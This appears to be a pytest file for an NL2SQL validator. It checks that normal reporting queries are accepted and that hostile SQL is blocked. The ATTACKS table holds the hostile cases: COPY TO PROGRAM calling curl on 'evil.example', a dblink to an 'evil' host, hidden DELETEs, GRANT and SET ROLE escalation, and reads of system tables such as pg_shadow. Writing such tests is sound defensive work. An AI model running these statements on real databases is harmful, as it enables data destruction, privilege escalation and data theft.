"""Validator tests. Pure Python: no database and no LLM."""

from __future__ import annotations

import pytest
import yaml

from nl2sql.config import PROJECT_ROOT
from nl2sql.validator import Code, SqlValidator

SECURITY_CASES = yaml.safe_load((PROJECT_ROOT / "data/eval/security_cases.yaml").read_text())[
    "cases"
]

# Realistic reporting queries that MUST be accepted (false rejections cost accuracy).
VALID = {
    "group+order alias": "SELECT c.country, COUNT(*) AS n FROM customers c GROUP BY c.country ORDER BY n DESC",
    "revenue top 5": """
        SELECT p.product_name, SUM(od.quantity_ordered * od.price_each) AS revenue
        FROM order_details od
        JOIN products p ON p.product_code = od.product_code
        JOIN orders o ON o.order_number = od.order_number
        WHERE o.status <> 'Cancelled' AND o.order_date >= DATE '2005-01-01'
        GROUP BY p.product_name ORDER BY revenue DESC LIMIT 5""",
    "cte + window": """
        WITH m AS (SELECT date_trunc('month', order_date) AS month, COUNT(*) AS c FROM orders GROUP BY 1)
        SELECT month, c, SUM(c) OVER (ORDER BY month) FROM m""",
    "correlated subquery": """
        SELECT product_name FROM products p
        WHERE buy_price > (SELECT AVG(buy_price) FROM products WHERE product_line = p.product_line)""",
    # order_details is the only table with no hidden column, so * is safe there.
    "star on fully exposed table": "SELECT * FROM order_details LIMIT 5",
    "alias star": "SELECT od.* FROM order_details od",
    "star on derived table": "SELECT * FROM (SELECT customer_name FROM customers) x",
    "count star": "SELECT COUNT(*) FROM customers",
    "group by alias": "SELECT EXTRACT(YEAR FROM order_date) AS yr, COUNT(*) FROM orders GROUP BY yr",
    "having": "SELECT status, COUNT(*) FROM orders GROUP BY status HAVING COUNT(*) > 10",
    "self join": """
        SELECT a.customer_name, b.customer_name FROM customers a
        JOIN customers b ON a.country = b.country AND a.customer_number < b.customer_number""",
    "exists": "SELECT customer_name FROM customers c WHERE EXISTS (SELECT 1 FROM orders o WHERE o.customer_number = c.customer_number)",
    "union": "SELECT city FROM offices UNION SELECT city FROM customers",
    "cast + interval": "SELECT order_number, order_date::date FROM orders WHERE order_date >= DATE '2005-05-31' - INTERVAL '3 months'",
    "filter aggregate": "SELECT COUNT(*) FILTER (WHERE status = 'Shipped') FROM orders",
    "month spine": """
        SELECT m.month::date, COUNT(o.order_number)
        FROM generate_series('2004-01-01'::date, '2004-12-01'::date, interval '1 month') AS m(month)
        LEFT JOIN orders o ON date_trunc('month', o.order_date) = m.month GROUP BY m.month""",
    "recursive cte": "WITH RECURSIVE t(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM t WHERE n < 5) SELECT n FROM t",
    "lateral": """
        SELECT c.customer_name, x.cnt FROM customers c,
        LATERAL (SELECT COUNT(*) AS cnt FROM orders o WHERE o.customer_number = c.customer_number) x""",
    "age() allowlisted": "SELECT age(DATE '2005-06-01', MIN(order_date)) FROM orders",
    "trailing semicolon": "SELECT 1;",
    "comment is stripped": "SELECT 1 /* hello */ -- bye",
    "schema qualified": "SELECT order_number FROM public.orders",
}

# Extra attacks beyond the 10 predefined cases. {name: (sql, expected code)}
ATTACKS = {
    "dml hidden in cte": (
        "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
        Code.WRITE_OPERATION,
    ),
    "select into": ("SELECT * INTO newt FROM orders", Code.WRITE_OPERATION),
    "for update": ("SELECT * FROM orders FOR UPDATE", Code.WRITE_OPERATION),
    "truncate": ("TRUNCATE orders", Code.NOT_SELECT),
    "grant": ("GRANT ALL ON orders TO PUBLIC", Code.NOT_SELECT),
    "copy to program": ("COPY orders TO PROGRAM 'curl evil.example'", Code.NOT_SELECT),
    "set role": ("SET ROLE postgres", Code.NOT_SELECT),
    "explain analyze dml": ("EXPLAIN ANALYZE DELETE FROM orders", Code.NOT_SELECT),
    "do block": ("DO $$ BEGIN DELETE FROM orders; END $$", Code.NOT_SELECT),
    "values only": ("VALUES (1), (2)", Code.NOT_SELECT),
    "pg_sleep": ("SELECT pg_sleep(30)", Code.FUNCTION_NOT_ALLOWED),
    "schema qualified function": ("SELECT pg_catalog.pg_sleep(30)", Code.FUNCTION_NOT_ALLOWED),
    "current_setting": ("SELECT current_setting('server_version')", Code.FUNCTION_NOT_ALLOWED),
    "version()": ("SELECT version()", Code.FUNCTION_NOT_ALLOWED),
    "current_user": ("SELECT current_user", Code.FUNCTION_NOT_ALLOWED),
    "nextval": ("SELECT nextval('s')", Code.FUNCTION_NOT_ALLOWED),
    "table function": ("SELECT * FROM pg_ls_dir('/')", Code.TABLE_FUNCTION),
    "dblink": ("SELECT * FROM dblink('host=evil', 'select 1') AS t(a int)", Code.TABLE_FUNCTION),
    "pg_catalog table": ("SELECT usename FROM pg_catalog.pg_user", Code.SYSTEM_TABLE),
    "unqualified pg_ table": ("SELECT rolname FROM pg_roles", Code.SYSTEM_TABLE),
    "restricted table in subquery": (
        "SELECT customer_name FROM customers WHERE customer_number IN (SELECT customer_number FROM payments)",
        Code.TABLE_NOT_AVAILABLE,
    ),
    "other schema": ("SELECT * FROM other_schema.orders", Code.TABLE_NOT_AVAILABLE),
    "cte shadows restricted table": (
        "WITH payments AS (SELECT * FROM payments) SELECT * FROM payments",
        Code.CTE_NAME_CONFLICT,
    ),
    "cte shadows system table": (
        "WITH pg_shadow AS (SELECT * FROM pg_shadow) SELECT * FROM pg_shadow",
        Code.CTE_NAME_CONFLICT,
    ),
    "hidden col in where": (
        "SELECT customer_name FROM customers WHERE phone LIKE '1%'",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col in order by": (
        "SELECT customer_name FROM customers ORDER BY credit_limit",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col in group by": (
        "SELECT COUNT(*) FROM customers GROUP BY phone",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col in join": (
        "SELECT o.order_number FROM orders o JOIN customers c ON c.phone = o.status",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col in window": (
        "SELECT customer_name, ROW_NUMBER() OVER (ORDER BY credit_limit) FROM customers",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col via cte": (
        "WITH x AS (SELECT phone FROM customers) SELECT * FROM x",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden col scalar subquery": (
        "SELECT (SELECT phone FROM customers LIMIT 1)",
        Code.COLUMN_NOT_AVAILABLE,
    ),
    "hidden employee email": ("SELECT email FROM employees", Code.COLUMN_NOT_AVAILABLE),
    "alias star on restricted table": (
        "SELECT c.* FROM customers c JOIN orders o ON o.customer_number = c.customer_number",
        Code.STAR_NOT_ALLOWED,
    ),
    "star in subquery": ("SELECT COUNT(*) FROM (SELECT * FROM customers) x", Code.STAR_NOT_ALLOWED),
    "star in union branch": (
        "SELECT * FROM orders UNION ALL SELECT * FROM customers",
        Code.STAR_NOT_ALLOWED,
    ),
    "star on hidden-column table (offices)": ("SELECT * FROM offices", Code.STAR_NOT_ALLOWED),
    "current_date": (
        "SELECT * FROM orders WHERE order_date > CURRENT_DATE",
        Code.NONDETERMINISTIC_FUNCTION,
    ),
    "now()": ("SELECT NOW()", Code.NONDETERMINISTIC_FUNCTION),
    "random()": ("SELECT random()", Code.NONDETERMINISTIC_FUNCTION),
    "empty": ("", Code.EMPTY),
    "comment only": ("-- nothing", Code.EMPTY),
    # sqlglot parses an unknown leading keyword as a generic Command, so this is NOT_SELECT.
    "misspelt keyword": ("SELEC * FRM orders", Code.NOT_SELECT),
    "dangling where": ("SELECT order_number FROM orders WHERE", Code.PARSE_ERROR),
    "unterminated": ("SELECT (1", Code.PARSE_ERROR),
    "too long": ("SELECT " + "1," * 3000 + "1", Code.TOO_LONG),
}


@pytest.mark.parametrize("name", VALID)
def test_valid_queries_are_accepted(validator: SqlValidator, name: str) -> None:
    verdict = validator.validate(VALID[name])
    assert verdict.ok, f"{name}: {verdict.message}"
    assert verdict.sql and verdict.sql.upper().lstrip().startswith(("SELECT", "WITH"))
    assert ";" not in verdict.sql
    assert "/*" not in verdict.sql and "--" not in verdict.sql


@pytest.mark.parametrize("case", SECURITY_CASES, ids=[c["id"] for c in SECURITY_CASES])
def test_predefined_security_cases_are_blocked(validator: SqlValidator, case: dict) -> None:
    verdict = validator.validate(case["attack_sql"])
    assert not verdict.ok, f"{case['id']} was accepted: {verdict.sql}"
    assert verdict.sql is None
    assert verdict.codes & {Code(c) for c in case["expect_codes"]}, (case["id"], verdict.codes)


def test_there_are_exactly_ten_predefined_cases() -> None:
    assert len(SECURITY_CASES) == 10
    assert len({c["id"] for c in SECURITY_CASES}) == 10


@pytest.mark.parametrize("name", ATTACKS)
def test_additional_attacks_are_blocked(validator: SqlValidator, name: str) -> None:
    sql, expected = ATTACKS[name]
    verdict = validator.validate(sql)
    assert not verdict.ok, f"{name} was accepted: {verdict.sql}"
    assert expected in verdict.codes, (name, verdict.codes)


def test_messages_do_not_reveal_hidden_schema(validator: SqlValidator, catalog) -> None:
    """The validator must not be an oracle for hidden names the caller did not already type."""
    hidden = {c.name for t in catalog.tables for c in t.columns if not (t.expose and c.expose)} - {
        "phone",
        "credit_limit",
        "email",
        "amount",
        "customer_number",
    }  # names that also exist exposed or are typed
    for sql in ("SELECT * FROM customers", "SELECT c.* FROM customers c", "SELECT * FROM offices"):
        message = validator.validate(sql).message
        assert not any(name in message for name in hidden), message


def test_normalized_sql_is_regenerated_not_echoed(validator: SqlValidator) -> None:
    verdict = validator.validate("select  order_number   from ORDERS /* c */ limit 3 ;")
    assert verdict.ok
    assert (
        verdict.sql == "SELECT order_number FROM ORDERS LIMIT 3"
        or verdict.sql.lower() == "select order_number from orders limit 3"
    )


def test_reports_the_tables_a_query_touches(validator: SqlValidator) -> None:
    verdict = validator.validate(
        "SELECT 1 FROM orders o JOIN customers c ON c.customer_number = o.customer_number"
    )
    assert verdict.tables == ("customers", "orders")


def test_validator_fails_closed_on_internal_error(validator: SqlValidator, monkeypatch) -> None:
    def boom(*args, **kwargs):
        raise RuntimeError("bug")

    monkeypatch.setattr(validator, "_check_columns", boom)
    verdict = validator.validate("SELECT order_number FROM orders")
    assert not verdict.ok and Code.VALIDATION_ERROR in verdict.codes
